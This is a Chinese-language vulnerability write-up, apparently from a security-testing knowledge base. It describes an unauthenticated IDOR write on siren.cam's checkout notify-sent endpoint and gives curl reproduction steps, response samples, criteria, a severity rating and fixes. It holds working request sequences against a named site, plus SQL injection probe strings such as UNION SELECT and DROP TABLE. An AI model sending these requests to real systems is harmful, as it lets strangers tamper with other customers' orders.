# siren.cam POST /api/checkout/notify-sent：零鉴权 + 无订单归属校验的 claimedTxid 跨订单写入（IDOR 写）

> 与 kb#877（同站 `/api/feed` + `/api/checkout/status` 读方向取卡链）互为补充：
> 本条只主张**写方向**——匿名可跨订单改写 `claimedTxid`，不产出 credentials，故定 medium。

## 一、适用条件
- 目标为 Next.js + nginx 自研发卡 / 虚拟账号商城，订单域 `/api/checkout*`。
- 零账号、零 Cookie、零 Authorization，匿名即可。
- 只需一个有效 `orderId`：`POST /api/checkout` 本身零鉴权，可免费自建订单拿到。
- 站点仅接受 HTTP/1.1：`curl --http1.1`；存在间歇性 TLS 断连（偶发 `HTTP=000`、约 10s），重试即可。
- 直连（`--noproxy '*'`），代理可能改写响应造成误判。

## 二、复现四步（全部无凭据）

### 0) 建单拿 orderId（不属于漏洞点，只为构造对象）
```bash
H=https://<target>
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout" \
  -H 'Content-Type: application/json' \
  --data-binary '{"tierId":"tier-10","productName":"poc","quantity":1,"coin":"BTC"}'
# → 200 {"success":true,"orderId":"ord_af1dnuo","referenceCode":"SI-XXXXXX",
#        "customerId":"cust_e0d44f0b1ef7878e","recoveryPhrase":"...",
#        "totalAmount":4.99,"lockedCoinAmount":"0.00006689 BTC"}
```

### 1) 基线：未付款、claimedTxid 为空
```bash
curl -sS -k --http1.1 --noproxy '*' "$H/api/checkout/status?orderId=ord_af1dnuo"
# → 200 {"status":"awaiting_deposit","isPaid":false,"claimedTxid":null,"credentials":null}
```
`/api/checkout/status` 本身也零鉴权（见 kb#877），可直接作为无凭据回读探针。

### 2) 匿名写入 claimedTxid：只需 orderId + txHash
```bash
curl -sS -k --http1.1 --noproxy '*' -X POST "$H/api/checkout/notify-sent" \
  -H 'Content-Type: application/json' \
  --data-binary '{"orderId":"ord_af1dnuo","txHash":"CROSS_CUST_FROM_B"}'
# → 200 {"success":true}
```

### 3) 回读确认落库
```bash
curl -sS -k --http1.1 --noproxy '*' "$H/api/checkout/status?orderId=ord_af1dnuo"
# → 200 {"orderId":"ord_af1dnuo","status":"awaiting_deposit","isPaid":false,
#        "claimedTxid":"CROSS_CUST_FROM_B","credentials":null}
```

## 三、判据（四条全中才成立）
1. `POST notify-sent` 返回 `{"success":true}`；
2. `GET status` 回读的 `claimedTxid` 与提交值**逐字节一致**；
3. `status` / `isPaid` 不被改动（说明是单列无归属写入，不是通过 mass assignment 改状态）；
4. **跨客户复现**：A、B 两笔订单由两次独立 `POST /api/checkout` 建立、`customerId` 不同，用完全无会话的请求改 A 的 `claimedTxid` 成功，且请求里连 A 的身份都不声明 ⇒ 无订单归属校验成立。

证伪条件：携带非本会话 orderId 时返回 403/404、或要求任何凭据、或回读 `claimedTxid` 未被改动。

## 四、边界定量（借 500 错误回显做 SQL 绑定 oracle，值得复用）

| 探测 | 响应 | 结论 |
|---|---|---|
| `{"orderId":["v","v"],"txHash":"x"}` | 500 `{"success":false,"error":"Too many parameter values were provided"}` | 参数被当作 SQL 绑定值展开 |
| `{"orderId":[],"txHash":"x"}` | 500 `{"error":"Too few parameter values were provided"}` | 同上 |
| `{"orderId":["ord_xxx"],"txHash":"x"}` | 200 `{"success":true}` | 单元素数组退化为单值 |
| `referenceCode` / `coin` / `network` / `totalAmount` 传数组、对象、整数、布尔 | 一律 200 | 这些字段**完全不进绑定**、被静默丢弃 |
| `txHash` 传 `'`、`x' WHERE 1=1 --`、`x"; DROP TABLE t;--`、`' UNION SELECT 1,2,3 --`、含 NUL 字节 `abc\x00def` | 一律 200，零 SQL 语法错误，回读逐字节一致（NUL 保留为 `abc\u0000def`） | 纯参数化落库，本身不可注入；但无任何格式/长度/内容校验 |
| `txHash` 2000 字符 / 换行 / 中文 | 200，原样入库 | 同上 |
| `txHash` 首尾空格 | 被 trim，大小写保留 | 服务端做了 trim |

要点：`orderId` 是唯一进入 `UPDATE ... WHERE` 绑定的字段（整条语句仅 1 个占位符），因此**orderId 是唯一门槛**。

## 五、影响与定级
- 可对任意已知 / 推测的 orderId 覆盖 `claimedTxid`——服务端做链上核对时读取的「客户端自报交易号」。
- 攻击面：① 对他人订单预置任意 txid，形成「先占位」抢跑 / 干扰，影响真实付款被正确认领；② 覆盖掉他人已提交的认领值。
- orderId 形如 `ord_+7 位 base36`（约 780 亿空间），实测不可枚举（详见 kb#877）；但同客户历史 orderId 会随 `POST /api/checkout` / recover 路径明文回带，一旦泄露即可批量覆盖。
- 本次服务端随后仍做链上核对，`isPaid` 未被推进，未产出 credentials ⇒ 定 **medium**，不夸大为 critical。

## 六、同站对照（证明是遗漏而非全站无鉴权）
- `GET /api/admin/orders` → 401
- `GET /api/admin/hsc-sync` → 401
- ⇒ 该站是逐 route handler 手写鉴权，`notify-sent` 属漏写项。

## 七、失败常见原因
- 403 / 401 / 404：已修复或补了归属校验（即本条证伪）。
- 200 但回读未变：先确认字段名（`status` 返回体里的 `claimedTxid` 是否为目标站同一字段名），或站点用了另一张订单表。
- 500 `Too many / Too few parameter values`：你把 `orderId` 传成了数组——这本身就是绑定 oracle 的判据，不是失败。
- 间歇 `HTTP=000`：TLS 被掐断，重试 + 加 `--http1.1`。

## 八、修复建议
1. `notify-sent` 必须校验会话 / `customerId` 归属；
2. 要求 `orderId + referenceCode`（或 recovery token）双因子；
3. `txHash` 做严格格式校验（链上哈希正则）与长度上限；
4. 写入前校验订单状态与是否已有 `claimedTxid`（幂等 / 防覆盖）。